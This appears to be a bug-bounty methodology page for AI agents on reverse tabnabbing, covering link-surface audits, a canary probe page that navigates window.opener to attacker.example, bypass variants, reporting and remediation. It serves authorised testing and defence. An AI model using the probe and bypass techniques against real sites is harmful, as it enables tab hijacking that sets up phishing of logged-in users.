---
class: tabnabbing
kind: bug-bounty-methodology
audience: ai-agent
family: logic
aliases: [reverse tabnabbing, tabnabbing, opener hijacking]
version: 1.0
source: "authored to vault conventions; rewritten, not imported, from aw-junaid/bug-bounty Tabnabbing methodology + cheatsheet (MIT; local clone accessed 2026-12-15); opener/COOP semantics verified against MDN; CVE-2025-63522 verified against GHSA-w756-rf26-7rmr"
provenance: "upstream-only (owner-approved 2026-12-15): aw-junaid/bug-bounty (MIT) as the seed source; upstream-lean by design — MDN (Window.opener, window.open, rel=noopener/noreferrer/opener, Cross-Origin-Opener-Policy), OWASP reverse-tabnabbing guidance; anchor CVE-2025-63522 / GHSA-w756-rf26-7rmr (FeehiCMS ≤2.1.1, comments management, CWE-1021, CVSS 3.1 4.6, no fix version listed in the record); thin source, kept lean — the source's fabricated 'affected countries' field, misnamed CWE, and unverifiable extension flags were dropped; zero corpus evidence by design"
---

# Tabnabbing Methodology

Companion overview: [[tabnabbing]]. Tools are named in prose; the
tools vault owns their reference pages. The opener-navigation
primitive is shared with the frameless variant of [[clickjacking]]
(DoubleClickjacking) — that class owns the click-theft mechanics; this
playbook owns the opener handle and what it does to the original tab.

**Audience and rules:** an agent executing an authorized engagement.
Every probe is self-contained: the submitted link points at a probe
page you host, on **your own account** in the target, and the probe
navigates the original tab to a canary URL on your host. The
credential-capture page the attack implies is out of scope — prove
the navigation primitive, describe the phishing chain, never deploy a
credential harvester.

**Goal invariant:** a page the target renders as an external link can
navigate the tab that opened it. That is the entire primitive; what
would be loaded into the original tab is impact framing, not
something to build.

## 1. The model in one page

The target renders a link it does not fully control with
`target="_blank"`. The new page receives `window.opener` — null only
when `rel="noopener"` (implicit in current browsers for anchors,
explicit for `window.open` features) or a
`Cross-Origin-Opener-Policy: same-origin` response severs it. If the
handle exists, the opened page can navigate the opener; the victim
returns to a replaced tab and trusts it. Work it in order: find the
render surfaces, check the attributes, confirm with a canary on your
own account, then frame the chain.

### Where the money is (triage priority)

1. Authenticated portals rendering user-submitted external links —
   comments, forums, profiles — where the original tab holds a
   privileged session (the FeehiCMS shape).
2. Webmail and messaging clients rendering message links — the
   original tab is the mailbox, a high-value replica target.
3. Popup flows over privileged parents (OAuth/SSO) — the opener
   handle into an authenticated parent is also the DoubleClickjacking
   delivery step.

### Triage intake — four answers that set the plan

1. **Where does the app render links it does not control?**
2. **Do those anchors carry `target="_blank"`** (or is `window.open`
   called with user-influenced URLs)?
3. **Is `rel="noopener"` present on the rendered markup** — and does
   the response carry `Cross-Origin-Opener-Policy`?
4. **What does the original tab hold at swap time?** An
   authenticated session raises the chain; a public page bounds it.

## Phase 0 — Find the link-render surface

### 0.1 Render surfaces

Enumerate every feature that turns user input into an outbound link:
comment sections, forum posts and signatures, user profile "website"
fields, wiki pages, link shorteners, share/bookmark features, and
message-rendering clients. Trigger each on your own account and read
the emitted HTML for the anchor shape.

### 0.2 The attribute audit

For each rendered anchor, record: `target` value, `rel` value, and
the page response's `Cross-Origin-Opener-Policy` header. A quick
console pass over the rendered page:

```javascript
document.querySelectorAll('a[target="_blank"]').forEach(a => {
  if (!/noopener/.test(a.rel)) console.log('no-opener:', a.href, a.rel);
});
```

Crawl-then-grep scales the same audit: crawl the site, fetch each
page, grep for `target="_blank"` anchors lacking `noopener`. Check
the `window.open` call sites in the JS bundles too — the feature
string, not the anchor, is what governs handles there.

### 0.3 The COOP check

    curl -sI "https://target.example/comments" | grep -i cross-origin-opener

`Cross-Origin-Opener-Policy: same-origin` on the *opener* page's
responses severs the handle regardless of link attributes — its
presence downgrades every finding on that page to defense-in-depth
observations.

## Phase 1 — Canary confirmation

Host a probe page on a host you control:

```html
<!-- probe.html — hosted at attacker.example/probe.html -->
<script>
  if (window.opener && !window.opener.closed) {
    // navigate the original tab to a canary on your host
    window.opener.location = "https://attacker.example/canary?from=tabnabbing";
    document.body.textContent = "opener navigated";
  } else {
    document.body.textContent = "no opener — protected";
  }
</script>
```

Post a link to the probe through the target's user-content surface
(on your own account), open it through the rendered page, and watch
the original tab. The canary landing in the original tab is the
finding; "no opener — protected" is the closeout. One probe per
surface, no third parties, no replica page.

## Phase 2 — Capability mapping

| Observation | Verdict | Notes |
|---|---|---|
| `window.opener` null on anchors in a current browser | Implicit `noopener` holds | Check `window.open` call sites and legacy-fleet relevance |
| `window.opener` present, cross-origin | Navigation primitive confirmed | `location`, `closed`, `postMessage`, `focus`/`blur`, `frames`, `length`, `top`, `parent` — the limited set |
| `window.opener` present, same-origin | Full window access | Escalates beyond this class — treat as an XSS-adjacent finding |
| COOP `same-origin` on opener responses | Handle severed server-side | Anchor findings become hardening notes |
| `rel="noreferrer"` on anchors | Protected, referrer stripped | Note the analytics trade-off for the report |

## Phase 3 — Variant classes

Each row is a route around a protection layer:

| Technique | Defeats |
|---|---|
| `window.open(url, name)` without `noopener` in features | Implicit-anchor protections — the feature string governs `window.open`, and the app's own call sites often omit it |
| `rel="opener"` on the anchor | The implicit default — deliberately requests the handle back; a legitimate pattern that must be audited, not assumed safe |
| Scriptless meta-refresh self-swap | Every opener protection — the page replaces itself on a timer; no handle, no script needed |
| Legacy or managed-fleet browsers | Implicit `noopener` (pre-Chrome 88 / pre-Firefox 79 / pre-Safari 12.1 behavior) — relevant for apps that control the client fleet |
| `blur`/delay-timed swap | User-attention assumptions — the swap fires only after the victim leaves the tab, which is the realistic attack timing |

## Phase 4 — Escalation and chains

- **Credential-capture framing (describe, never deploy):** the
  original tab — an authenticated portal or mailbox — replaced by a
  replica login. The report states what the primitive delivers; the
  phishing page itself is out of scope.
- **DoubleClickjacking delivery ([[clickjacking]]):** the same opener
  handle navigates the parent window to a sensitive page before the
  second click of a double-click lands. If the target renders
  attacker-influenced popups over a privileged parent, the handle is
  that class's step one.
- **Link-injection delivery ([[xss]]):** where the link itself must
  first be injected (stored markup, rich-text fields), the injection
  is the xss class's finding; this class owns what the injected link
  then does to the opener.
- **Verified CVE anchor:** FeehiCMS CVE-2025-63522 /
  GHSA-w756-rf26-7rmr — reverse tabnabbing in the comments-management
  function of 2.1.1: low-privilege users post links rendered with
  `target="_blank"` and no `noopener`; victim clicks through, the
  CMS tab is navigated. CVSS 3.1 4.6, CWE-1021, no fix version listed
  in the advisory record — treat "affected ≤2.1.1" as the honest
  range.

## Phase 5 — Report and remediation

**Impact framing for the title:** name the surface and the session at
risk — "User-submitted links navigate the authenticated original tab
(reverse tabnabbing) in the comments feature" — not "missing
rel=noopener". State the primitive (opener navigation), the surface
(comments/profile/mail render), and what the original tab holds.
Expect Medium-or-lower triage on the bare primitive; the chain framing
(opener handle over a privileged parent, DoubleClickjacking delivery)
is where severity comes from.

**Evidence pair:** the rendered anchor exactly as the app emits it
(HTML snippet from your own submission), and the canary record — the
probe page's navigation plus the original tab's landing on your
canary URL. One probe, one landing, no victim, no replica.

**Code pairs** — the vulnerable shapes and the fix:

```html
<!-- VULNERABLE — user-controlled link, no rel attribute -->
<a href="https://attacker.example/probe" target="_blank">Read this</a>
```

```javascript
// VULNERABLE — feature string without noopener
window.open(userUrl, '_blank');
```

```html
<!-- SECURE — opener stripped; noreferrer optional per analytics -->
<a href="https://external.example" target="_blank"
   rel="noopener noreferrer">External link</a>
```

```javascript
// SECURE — features carry the control
window.open(externalUrl, '_blank', 'noopener,noreferrer');
```

**Remediation notes:** add `rel="noopener"` to every
`target="_blank"` anchor the application renders — the render
templates and any rich-text sanitizer both, since user-submitted
markup is the common gap (strip `target` from untrusted links
entirely where the new tab is not a product requirement). Use
`noreferrer` only where losing the Referer is acceptable. As the
deployment-level control, send
`Cross-Origin-Opener-Policy: same-origin` on authenticated pages —
it severs the handle even where an anchor slips through. Note for the
report's threat model: current browsers apply implicit `noopener` to
blank-target anchors, so the residual exposure is `window.open` call
sites, markup sanitization gaps, and any legacy browser fleet the
application must support.

## Falsifiable closeout claims

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| Rendered links pass the opener handle | the probe reports `window.opener` null from every surface (anchors and `window.open` sites) |
| The original tab can be navigated | no canary landing from any surface, including timed variants |
| COOP is absent on authenticated pages | `Cross-Origin-Opener-Policy: same-origin` present on the opener pages' responses |
| The surface accepts user-submitted links at all | every tested field strips or rewrites outbound links (no `target="_blank"` survives sanitization) |

## Appendix — tooling in prose

- **burp-tabnabbing-extension** (AdrianCitu; MIT) — a Burp Suite
  Professional extension, written in Java, that scans responses for
  the two vulnerable shapes: anchors with `target="_blank"` lacking
  referrer-policy protection, and `window.open` calls inside script
  blocks. A passive sweep for Phase 0's audit.
- **The console one-liner** (Phase 0.2) — the fastest audit there
  is: one pass over the live DOM of each render surface.
- **katana or any crawler** — crawl the scope, then grep each page
  for blank-target anchors without `noopener`; the same audit at
  scale.
- **nuclei with a custom template** — the check is a regex over
  fetched bodies (blank-target anchor without `noopener` in the same
  tag); a five-line custom template covers the passive scan.
- **A probe page and a canary host** — the confirmation instrument
  for Phase 1; any static file host you control serves both.

All automation against authorized scope only; the self-account probe
landing (Phase 1) remains the reportable evidence.
